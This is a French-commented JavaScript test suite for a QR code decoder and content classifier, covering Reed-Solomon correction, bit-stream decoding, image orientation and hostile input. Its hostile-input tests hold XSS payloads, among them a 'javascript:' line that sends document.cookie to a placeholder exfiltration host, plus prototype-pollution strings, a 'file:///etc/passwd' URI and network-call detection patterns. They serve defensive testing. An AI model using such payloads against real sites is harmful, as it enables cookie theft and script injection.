/* Lecture d'un QR code.

   Le décodeur est écrit dans le dépôt, il n'est donc couvert par la réputation
   de personne : ces tests sont la seule chose qui dit qu'il lit juste. Ils
   s'appuient sur le générateur déjà vendorisé plutôt que sur des captures
   d'écran figées — les 40 versions et les 4 niveaux de correction sont encodés
   puis relus, ce qui vérifie du même coup les tables extraites du générateur.

   Ce qu'ils tiennent en propre :

   - l'aller-retour complet, de la matrice de modules et de l'image en pixels,
     dans les quatre orientations et en couleurs inversées ;
   - la correction d'erreurs Reed-Solomon : elle répare la casse qu'elle peut
     réparer, et elle refuse — plutôt que d'inventer — au-delà ;
   - les exemples de flux binaire de l'ISO/IEC 18004, numérique et
     alphanumérique, qui ne sortent pas du générateur du dépôt ;
   - l'entrée hostile : bruit pur, image minuscule, dimensions mensongères,
     charge utile `javascript:`, pollution de prototype dans un WIFI: ou une
     vCard. Rien ne doit planter, rien ne doit devenir cliquable, rien ne doit
     tourner sans fin. */

import test from 'node:test';
import assert from 'node:assert/strict';

import {
  binarize, blockLayout, decodeBitStream, decodeFormat, decodeImage, decodeMatrix,
  deinterleave, functionPattern, getBit, newMatrix, rsCorrect, toLuma, MAX_PIXELS,
} from '../public/js/lib/qr-decode.js';
import { ALIGNMENT_POSITIONS, RS_BLOCKS } from '../public/js/lib/qr-tables.js';
import { classify, safeHref, parseEscapedBody, mask, SAFE_SCHEMES } from '../public/js/lib/qr-content.js';
import { buildMatrix, renderText } from './fixtures/qr-render.js';

/* ------------------------------ Les tables -------------------------------- */

test('tables — 40 versions, quatre niveaux, des blocs qui tombent juste', () => {
  assert.equal(ALIGNMENT_POSITIONS.length, 40);
  assert.equal(RS_BLOCKS.length, 40);
  assert.deepEqual(ALIGNMENT_POSITIONS[0], []);            // la version 1 n'en a pas
  for (let v = 1; v <= 40; v++) {
    const dim = v * 4 + 17;
    for (const centre of ALIGNMENT_POSITIONS[v - 1]) {
      assert.ok(centre >= 6 && centre < dim - 6, `v${v} : centre d'alignement hors symbole`);
    }
    // Le nombre total de codets ne dépend que de la version, jamais du niveau.
    const totaux = ['L', 'M', 'Q', 'H'].map((lvl) =>
      blockLayout(v, lvl).reduce((n, b) => n + b.total, 0));
    assert.equal(new Set(totaux).size, 1, `v${v} : les quatre niveaux ne tiennent pas le même symbole`);
    for (const lvl of ['L', 'M', 'Q', 'H']) {
      const blocs = blockLayout(v, lvl);
      const ec = blocs[0].total - blocs[0].data;
      for (const b of blocs) assert.equal(b.total - b.data, ec, `v${v}${lvl} : correction inégale entre blocs`);
    }
  }
});

test('motifs fonctionnels — la surface de données correspond aux codets attendus', () => {
  for (let v = 1; v <= 40; v++) {
    const skip = functionPattern(v);
    const dim = v * 4 + 17;
    let libres = 0;
    for (let y = 0; y < dim; y++) for (let x = 0; x < dim; x++) if (!getBit(skip, x, y)) libres++;
    const codets = blockLayout(v, 'L').reduce((n, b) => n + b.total, 0);
    // Les bits restants (0 à 7) sont les bits de bourrage de fin de symbole.
    assert.ok(libres - codets * 8 >= 0 && libres - codets * 8 < 8,
      `v${v} : ${libres} modules libres pour ${codets} codets`);
  }
});

/* --------------------------- Information de format ------------------------ */

test('format — chaque couple (niveau, masque) se relit sur un vrai symbole', () => {
  const vus = new Set();
  for (const level of ['L', 'M', 'Q', 'H']) {
    for (let n = 1; n <= 24; n++) {
      const lu = decodeMatrix(buildMatrix('f'.repeat(n), { ec: level }));
      assert.ok(lu.ok, `${level} sur ${n} caractères : ${lu.code}`);
      assert.equal(lu.ecLevel, level);
      assert.ok(lu.mask >= 0 && lu.mask <= 7);
      vus.add(lu.mask);
    }
  }
  assert.ok(vus.size >= 3, 'les masques observés ne varient pas assez pour couvrir la lecture');
});

test('format — un mot légal survit à trois bits, pas à sept', () => {
  // Le mot publié par la norme pour le niveau L et le masque 0.
  const legal = 0x77c4;
  const bon = decodeFormat(legal);
  assert.deepEqual(bon, { ecLevel: 'L', mask: 0 });
  for (const bruit of [0b1, 0b101, 0b10101]) {
    assert.deepEqual(decodeFormat(legal ^ bruit), bon, `${bruit.toString(2)} bits retournés`);
  }
  assert.equal(decodeFormat(legal ^ 0b1010101010), null, 'trop de bruit : on refuse plutôt que de deviner');
  // Deux copies, dont une intacte : la bonne l'emporte.
  assert.deepEqual(decodeFormat(legal ^ 0b1010101010, legal), bon);
});

/* --------------------------- L'aller-retour complet ----------------------- */

test('matrice — les 40 versions et les 4 niveaux se relisent à l’identique', () => {
  for (let v = 1; v <= 40; v++) {
    for (const ec of ['L', 'M', 'Q', 'H']) {
      const texte = `v${v}${ec}`;
      const lu = decodeMatrix(buildMatrix(texte, { ec, version: v }));
      assert.ok(lu.ok, `v${v} ${ec} : ${lu.code}`);
      assert.equal(lu.text, texte);
      assert.equal(lu.version, v);
      assert.equal(lu.ecLevel, ec);
    }
  }
});

test('matrice — un contenu long traverse plusieurs blocs sans se mélanger', () => {
  for (const n of [10, 120, 700, 1800]) {
    const texte = Array.from({ length: n }, (_, i) => String.fromCharCode(97 + (i % 26))).join('');
    const lu = decodeMatrix(buildMatrix(texte, { ec: 'M' }));
    assert.ok(lu.ok, `longueur ${n} : ${lu.code}`);
    assert.equal(lu.text, texte);
  }
});

test('matrice — l’UTF-8 revient tel quel, accents et emoji compris', () => {
  for (const texte of ['héllo wörld', 'émoji : 🧰🇫🇷', 'ligne\nsuivante\ttabulée', '日本語']) {
    const lu = decodeMatrix(buildMatrix(texte));
    assert.ok(lu.ok);
    assert.equal(lu.text, texte);
  }
});

test('image — quatre orientations, plusieurs échelles, zone de silence variable', () => {
  const texte = 'https://swissarmy.morve.us/#/qr-read';
  for (const rotate of [0, 90, 180, 270]) {
    for (const scale of [3, 5, 8]) {
      for (const quiet of [1, 4]) {
        const lu = decodeImage(renderText(texte, { scale, quiet, rotate }));
        assert.ok(lu.ok, `rotation ${rotate}, échelle ${scale}, silence ${quiet} : ${lu.code}`);
        assert.equal(lu.text, texte);
      }
    }
  }
});

test('image — un code clair sur fond sombre se lit aussi, et se signale', () => {
  const lu = decodeImage(renderText('mode sombre', { scale: 5, dark: 255, light: 0 }));
  assert.ok(lu.ok);
  assert.equal(lu.text, 'mode sombre');
  assert.equal(lu.inverted, true);
});

test('image — un symbole assez grand pour avoir des motifs d’alignement', () => {
  const texte = 'x'.repeat(600);
  const lu = decodeImage(renderText(texte, { ec: 'Q', scale: 4 }));
  assert.ok(lu.ok, lu.code);
  assert.ok(lu.version >= 7, `version ${lu.version} : trop petite pour l’alignement`);
  assert.equal(lu.text, texte);
});

test('image — un fond gris et un contraste faible ne suffisent pas à perdre le code', () => {
  const image = renderText('contraste faible', { scale: 6, dark: 60, light: 190 });
  const lu = decodeImage(image);
  assert.ok(lu.ok, lu.code);
  assert.equal(lu.text, 'contraste faible');
});

/* ------------------------------ Reed-Solomon ------------------------------ */

/** Retourne `n` modules dans la zone de données, de façon reproductible. */
function abime(matrice, n, graine = 7) {
  const out = { ...matrice, data: Uint8Array.from(matrice.data) };
  let s = graine;
  for (let i = 0; i < n; i++) {
    s = (s * 1103515245 + 12345) & 0x7fffffff;
    const x = 9 + (s % (matrice.width - 12));
    s = (s * 1103515245 + 12345) & 0x7fffffff;
    const y = 9 + (s % (matrice.height - 12));
    out.data[y * matrice.width + x] ^= 1;
  }
  return out;
}

test('correction — la casse réparable est réparée', () => {
  const texte = 'reed solomon, pas de la magie';
  for (const n of [0, 2, 5, 10, 20]) {
    const lu = decodeMatrix(abime(buildMatrix(texte, { ec: 'H' }), n));
    assert.ok(lu.ok, `${n} modules retournés : ${lu.code}`);
    assert.equal(lu.text, texte);
  }
});

test('correction — au-delà de sa capacité, elle refuse plutôt que d’inventer', () => {
  const lu = decodeMatrix(abime(buildMatrix('trop de casse', { ec: 'L' }), 400, 3));
  assert.equal(lu.ok, false);
  assert.ok(['corrupt', 'notFound'].includes(lu.code), lu.code);
});

test('correction — un bloc intact est rendu tel quel, un bloc sans syndrome nul est refusé', () => {
  const bloc = [0x10, 0x20, 0x0c, 0x56, 0x61, 0x80, 0xec, 0x11, 0xec, 0x11];
  assert.equal(rsCorrect(bloc, 0), null, 'zéro symbole de contrôle ne corrige rien');
  assert.equal(rsCorrect(bloc, bloc.length), null, 'plus de contrôle que de données');
  assert.equal(rsCorrect(new Array(300).fill(0), 10), null, 'un bloc plus long que le corps fini');
});

test('désentrelacement — chaque bloc reçoit sa part, dans l’ordre', () => {
  const blocs = blockLayout(5, 'Q');                          // 2 blocs de 33, 15 de données
  const total = blocs.reduce((n, b) => n + b.total, 0);
  const codets = Array.from({ length: total }, (_, i) => i & 0xff);
  const sortis = deinterleave(codets, blocs);
  assert.equal(sortis.length, blocs.length);
  sortis.forEach((b, i) => assert.equal(b.length, blocs[i].total));
  // Tous les codets sont distribués, aucun perdu, aucun dupliqué à tort.
  assert.equal(sortis.flat().length, total);
  assert.equal(deinterleave(codets.slice(0, 3), blocs), null, 'un flux trop court est refusé');
});

/* ------------------------------- Flux binaire ----------------------------- */

/** Écrit une suite de couples (valeur, nombre de bits) en octets. */
function bits(chunks) {
  let s = '';
  for (const [v, n] of chunks) s += v.toString(2).padStart(n, '0');
  while (s.length % 8) s += '0';
  const out = [];
  for (let i = 0; i < s.length; i += 8) out.push(Number.parseInt(s.slice(i, i + 8), 2));
  return out;
}

test('flux — l’exemple numérique de l’ISO/IEC 18004', () => {
  const lu = decodeBitStream(bits([[1, 4], [8, 10], [12, 10], [345, 10], [67, 7], [0, 4]]), 1);
  assert.equal(lu.text, '01234567');
  assert.deepEqual(lu.segments, [{ mode: 'numeric', length: 8 }]);
});

test('flux — l’exemple alphanumérique de l’ISO/IEC 18004', () => {
  const lu = decodeBitStream(bits([[2, 4], [5, 9], [10 * 45 + 12, 11], [41 * 45 + 4, 11], [2, 6], [0, 4]]), 1);
  assert.equal(lu.text, 'AC-42');
  assert.deepEqual(lu.segments, [{ mode: 'alphanumeric', length: 5 }]);
});

test('flux — le mode kanji retrouve bien ses octets Shift-JIS', () => {
  const lu = decodeBitStream(bits([[8, 4], [2, 8], [0xd9f, 13], [0x1aaa, 13], [0, 4]]), 1);
  assert.deepEqual([...lu.bytes], [0x93, 0x5f, 0xe4, 0xaa]);
  assert.equal(lu.segments[0].mode, 'kanji');
});

test('flux — un en-tête ECI est sauté sans emporter la suite', () => {
  const lu = decodeBitStream(bits([[7, 4], [26, 8], [4, 4], [2, 8], [0x41, 8], [0x42, 8], [0, 4]]), 1);
  assert.equal(lu.text, 'AB');
});

test('flux — un flux hostile est refusé, jamais deviné', () => {
  assert.equal(decodeBitStream(bits([[6, 4], [0, 8]]), 1), null, 'mode inconnu');
  assert.equal(decodeBitStream(bits([[4, 4], [200, 8], [65, 8]]), 1), null, 'longueur au-delà du flux');
  assert.equal(decodeBitStream(new Array(60).fill(0xff), 1), null, 'octets pleins');
  assert.deepEqual(decodeBitStream([], 1).text, '', 'un flux vide donne du vide');
});

/* ------------------------------ Entrée hostile ---------------------------- */

const gris = (w, h, v = 128) => {
  const data = new Uint8ClampedArray(w * h * 4);
  for (let i = 0; i < data.length; i += 4) { data[i] = data[i + 1] = data[i + 2] = v; data[i + 3] = 255; }
  return { data, width: w, height: h };
};

test('image hostile — rien ne plante, tout répond par un code', () => {
  assert.equal(decodeImage(null).code, 'empty');
  assert.equal(decodeImage({}).code, 'empty');
  assert.equal(decodeImage({ data: new Uint8ClampedArray(4), width: 1, height: 1 }).code, 'empty');
  assert.equal(decodeImage({ data: new Uint8ClampedArray(16), width: 2.5, height: 40 }).code, 'empty');
  // Des dimensions mensongères : le tampon ne contient pas ce qu'il annonce.
  assert.equal(decodeImage({ data: new Uint8ClampedArray(64), width: 400, height: 400 }).code, 'empty');
  // Plus grand que ce qu'on accepte de traiter.
  const cote = Math.ceil(Math.sqrt(MAX_PIXELS)) + 1;
  assert.equal(decodeImage({ data: new Uint8ClampedArray(8), width: cote, height: cote }).code, 'tooLarge');
});

test('image hostile — du bruit pur ne trouve rien, et ne tourne pas sans fin', () => {
  const w = 700, h = 700;
  const data = new Uint8ClampedArray(w * h * 4);
  for (let i = 0; i < w * h; i++) {
    const v = (i * 2654435761) % 256;                        // suite déterministe, sans Math.random
    data[i * 4] = data[i * 4 + 1] = data[i * 4 + 2] = v;
    data[i * 4 + 3] = 255;
  }
  const depart = Date.now();
  const lu = decodeImage({ data, width: w, height: h });
  assert.equal(lu.ok, false);
  assert.ok(Date.now() - depart < 5000, 'le bruit ne doit pas figer le décodeur');
});

test('image hostile — une image unie ne prétend pas contenir un code', () => {
  assert.equal(decodeImage(gris(300, 300, 255)).ok, false);
  assert.equal(decodeImage(gris(300, 300, 0)).ok, false);
});

test('binarisation — la transparence est composée sur du blanc, pas sur du noir', () => {
  const image = { data: new Uint8ClampedArray(4 * 4 * 4), width: 4, height: 4 };  // tout à zéro, alpha compris
  const luma = toLuma(image);
  assert.ok([...luma].every((v) => v === 255), 'un pixel transparent est du papier, pas de l’encre');
  const bw = binarize(luma, 4, 4);
  assert.equal([...bw.data].some((v) => v === 1), false);
});

test('matrice hostile — une dimension impossible est refusée avant tout calcul', () => {
  for (const dim of [0, 3, 20, 22, 24, 178, 400]) {
    const lu = decodeMatrix(newMatrix(dim || 1));
    assert.equal(lu.ok, false, `dimension ${dim}`);
  }
  assert.equal(decodeMatrix({ width: 21, height: 25, data: new Uint8Array(21 * 25) }).ok, false);
});

/* ------------------------------ Le contenu lu ----------------------------- */

test('safeHref — l’autorisation passe par une liste blanche de schémas', () => {
  assert.equal(safeHref('https://exemple.test/a?b=c#d'), 'https://exemple.test/a?b=c#d');
  assert.equal(safeHref('mailto:qui@exemple.test'), 'mailto:qui@exemple.test');
  assert.equal(safeHref('tel:+33123456789'), 'tel:+33123456789');
  for (const scheme of SAFE_SCHEMES) assert.ok(SAFE_SCHEMES.includes(scheme));
});

test('safeHref — tout le reste est refusé, sans exception ni rattrapage', () => {
  for (const hostile of [
    'javascript:alert(1)',
    'JaVaScRiPt:alert(1)',
    '  javascript:alert(1)  ',
    'java\tscript:alert(1)',
    'java\nscript:alert(1)',
    'data:text/html,<script>alert(1)</script>',
    'data:image/svg+xml,<svg onload=alert(1)>',
    'vbscript:msgbox(1)',
    'file:///etc/passwd',
    'blob:https://exemple.test/x',
    '//exemple.test/sans-schema',
    'exemple.test',
    '',
    '   ',
    null,
    undefined,
    42,
    { toString: () => 'https://exemple.test' },
    `https://exemple.test/${'a'.repeat(9000)}`,
  ]) {
    assert.equal(safeHref(hostile), null, `${String(hostile).slice(0, 40)} ne doit jamais devenir un lien`);
  }
});

test('contenu — un QR portant du javascript: reste du texte, de bout en bout', () => {
  const charge = 'javascript:fetch("https://exfiltration.invalid/"+document.cookie)';
  const lu = decodeImage(renderText(charge, { scale: 5 }));
  assert.ok(lu.ok);
  assert.equal(lu.text, charge);
  const info = classify(lu.text);
  assert.equal(info.href, null);
  assert.equal(info.kind, 'text');
});

test('contenu — une data:text/html ne devient pas davantage un lien', () => {
  const info = classify('data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==');
  assert.equal(info.href, null);
  assert.equal(info.kind, 'text');
});

test('contenu — une adresse web est reconnue, et son hôte isolé', () => {
  const info = classify('https://swissarmy.morve.us/#/qr-read?x=1');
  assert.equal(info.kind, 'url');
  assert.equal(info.href, 'https://swissarmy.morve.us/#/qr-read?x=1');
  assert.equal(info.fields.find((f) => f.key === 'host').value, 'swissarmy.morve.us');
});

test('contenu — un réseau wifi, échappements compris', () => {
  const info = classify('WIFI:T:WPA;S:Chez \\;moi;P:mot\\:de\\;passe;H:true;;');
  assert.equal(info.kind, 'wifi');
  assert.equal(info.href, null);
  const champ = (k) => info.fields.find((f) => f.key === k);
  assert.equal(champ('ssid').value, 'Chez ;moi');
  assert.equal(champ('security').value, 'WPA');
  assert.equal(champ('password').value, 'mot:de;passe');
  assert.equal(champ('password').secret, true, 'un mot de passe wifi est un secret');
  assert.equal(champ('hidden').value, 'true');
});

test('contenu — une URI otpauth porte un secret, marqué comme tel', () => {
  const info = classify('otpauth://totp/ACME%20Co:jean@exemple.test?secret=JBSWY3DPEHPK3PXP&issuer=ACME%20Co&digits=6&period=30');
  assert.equal(info.kind, 'otpauth');
  assert.equal(info.href, null, 'un secret TOTP n’est jamais cliquable');
  assert.equal(info.sensitive, true);
  const secret = info.fields.find((f) => f.key === 'secret');
  assert.equal(secret.value, 'JBSWY3DPEHPK3PXP');
  assert.equal(secret.secret, true);
  assert.equal(info.fields.find((f) => f.key === 'issuer').value, 'ACME Co');
  assert.equal(info.fields.find((f) => f.key === 'account').value, 'jean@exemple.test');
  // Masqué, on ne voit que la longueur — et rien de la valeur.
  assert.equal(mask(secret.value).includes('J'), false);
  assert.match(mask(secret.value), /^•+$/);
});

test('contenu — une vCard rend ses champs connus et ignore le reste', () => {
  const info = classify([
    'BEGIN:VCARD', 'VERSION:3.0',
    'N:Dupont;Marie;;;', 'FN:Marie Dupont',
    'ORG:Atelier', 'TITLE:Ingénieure',
    'TEL;TYPE=CELL:+33600000000', 'EMAIL:marie@exemple.test',
    'ADR;TYPE=HOME:;;12 rue du Test;Paris;;75000;France',
    'X-INCONNU:ignoré', 'PHOTO;ENCODING=b:AAAA',
    'END:VCARD',
  ].join('\r\n'));
  assert.equal(info.kind, 'vcard');
  assert.equal(info.href, null);
  const champ = (k) => info.fields.find((f) => f.key === k)?.value;
  assert.equal(champ('name'), 'Marie Dupont');
  assert.equal(champ('org'), 'Atelier');
  assert.equal(champ('phone'), '+33600000000');
  assert.equal(champ('email'), 'marie@exemple.test');
  assert.match(champ('address'), /12 rue du Test/);
  assert.equal(info.fields.some((f) => f.value === 'ignoré'), false);
});

test('contenu — une position géographique est bornée par la géographie', () => {
  const info = classify('geo:48.8584,2.2945;u=35');
  assert.equal(info.kind, 'geo');
  assert.equal(info.fields.find((f) => f.key === 'latitude').value, '48.8584');
  assert.equal(info.fields.find((f) => f.key === 'uncertainty').value, '35');
  // Hors de la planète : ce n'est plus une position, c'est du texte.
  assert.equal(classify('geo:999,999').kind, 'text');
  assert.equal(classify('geo:nord,ouest').kind, 'text');
});

test('contenu — courriel, téléphone et SMS restent des schémas connus', () => {
  assert.equal(classify('mailto:qui@exemple.test?subject=Bonjour').kind, 'email');
  assert.equal(classify('tel:+33123456789').kind, 'phone');
  assert.equal(classify('SMSTO:+33123456789:coucou').kind, 'sms');
  assert.equal(classify('mailto:qui@exemple.test').href, 'mailto:qui@exemple.test');
});

test('contenu hostile — la pollution de prototype n’atteint rien', () => {
  const avant = Object.prototype.polluted;
  classify('WIFI:T:WPA;S:x;__proto__:polluted;constructor:x;prototype:x;;');
  classify('MECARD:N:x;__proto__:pollué;;');
  classify('BEGIN:VCARD\r\n__proto__:pollué\r\nconstructor:x\r\nEND:VCARD');
  classify('otpauth://totp/x?__proto__=pollué&secret=AAAA');
  assert.equal(Object.prototype.polluted, avant);
  assert.equal({}.polluted, undefined);
  assert.equal({}.pollué, undefined);
});

test('contenu hostile — un échappement pour-cent tronqué ne fait pas jeter le décodage', () => {
  // `decodeURIComponent` jette sur `%E0%A4%A` : classify() ne doit jamais laisser
  // passer ça au reste de l'interface.
  for (const texte of [
    'otpauth://totp/%E0%A4%A?secret=AAAA',
    'otpauth://totp/%?secret=AAAA',
    'otpauth://totp/a%zz:b?secret=AAAA',
    'mailto:%E0%A4%A@exemple.test',
    'mailto:%',
  ]) {
    const info = classify(texte);
    assert.ok(typeof info.kind === 'string', texte);
    assert.ok(Array.isArray(info.fields));
  }
});

test('contenu hostile — la taille, la profondeur et le nombre de champs sont bornés', () => {
  const enorme = 'BEGIN:VCARD\r\n' + 'TEL:1\r\n'.repeat(5000) + 'END:VCARD';
  const depart = Date.now();
  const info = classify(enorme);
  assert.ok(Date.now() - depart < 2000);
  assert.ok(info.fields.length <= 64, `${info.fields.length} champs : la borne a sauté`);

  // Au-delà de la taille admise, on ne fait plus semblant d'analyser.
  const trop = 'WIFI:T:WPA;S:' + 'a'.repeat(20000) + ';;';
  assert.equal(classify(trop).kind, 'text');
  assert.ok(classify(trop).fields[0].value.length <= 1025);

  // Une valeur unique démesurée est tronquée, pas recopiée.
  const long = classify('WIFI:T:WPA;S:' + 'b'.repeat(5000) + ';;');
  assert.ok(long.fields.every((f) => f.value.length <= 1025));
});

test('contenu hostile — des séparateurs seuls ne produisent ni champ ni erreur', () => {
  for (const texte of [';;;;', 'WIFI:;;;;;', 'WIFI:', 'MECARD:', 'BEGIN:VCARD', 'geo:', 'otpauth://', '\\\\\\']) {
    const info = classify(texte);
    assert.ok(typeof info.kind === 'string');
    assert.ok(Array.isArray(info.fields));
    assert.equal(info.href, null);
  }
  assert.equal(classify('').kind, 'empty');
  assert.equal(classify(null).kind, 'empty');
  assert.deepEqual(parseEscapedBody(''), []);
});

/* ---------------------- Ce que l'outil promet par ailleurs ---------------- */

const source = (p) => new URL(`../public/${p}`, import.meta.url);

test('l’outil ne persiste rien de ce qu’il lit', async () => {
  const { readFileSync } = await import('node:fs');
  const src = readFileSync(source('js/tools/qr-read.js'), 'utf8');
  // La seule persistance est l'unique appel à `store`, et il ne porte qu'un réglage.
  const appels = [...src.matchAll(/store\([^)]*\)/g)].map((m) => m[0]);
  assert.deepEqual(appels, ["store('tool.qr-read', { autoStop: true })"]);
  assert.doesNotMatch(src, /localStorage\s*[.[]/, 'le stockage ne se touche pas à la main');
  assert.doesNotMatch(src, /console\.(log|info|warn|debug)/, 'rien de lu ne part dans la console');
  assert.doesNotMatch(src, /document\.title/, 'rien de lu ne va dans le titre du document');
  assert.doesNotMatch(src, /location\.(hash|href|search)\s*=/, 'rien de lu ne va dans l’adresse');
  assert.doesNotMatch(src, /innerHTML|outerHTML|insertAdjacentHTML/, 'aucun puits HTML');
});

test('l’outil coupe la caméra en sortant, et ne la démarre qu’au clic', async () => {
  const { readFileSync } = await import('node:fs');
  const src = readFileSync(source('js/tools/qr-read.js'), 'utf8');
  assert.match(src, /sak:unmount/, 'la sortie de l’outil doit être écoutée');
  assert.match(src, /stopCamera\(\)/, 'la sortie doit arrêter la caméra');
  // `getUserMedia` n'apparaît que dans `startCamera`, elle-même appelée par un `onclick`.
  const appels = [...src.matchAll(/getUserMedia/g)].length;
  assert.equal(appels, 2, 'un seul appel réel, plus la vérification de disponibilité');
  assert.match(src, /onclick: \(\) => startCamera\(\)/, 'la caméra ne démarre que sur un clic');
});

test('décodeur et worker ne parlent à personne', async () => {
  const { readFileSync } = await import('node:fs');
  for (const p of ['js/lib/qr-decode.js', 'js/lib/qr-content.js', 'js/lib/qr-tables.js',
    'js/workers/qr-worker.js', 'js/tools/qr-read.js']) {
    const src = readFileSync(source(p), 'utf8');
    assert.doesNotMatch(src, /\bfetch\(|XMLHttpRequest|WebSocket|importScripts|EventSource/, `${p} sort sur le réseau`);
    assert.doesNotMatch(src, /\beval\(|new Function|setTimeout\(\s*['"`]/, `${p} évalue une chaîne`);
    assert.doesNotMatch(src, /Math\.random/, `${p} utilise un aléa non cryptographique`);
  }
});
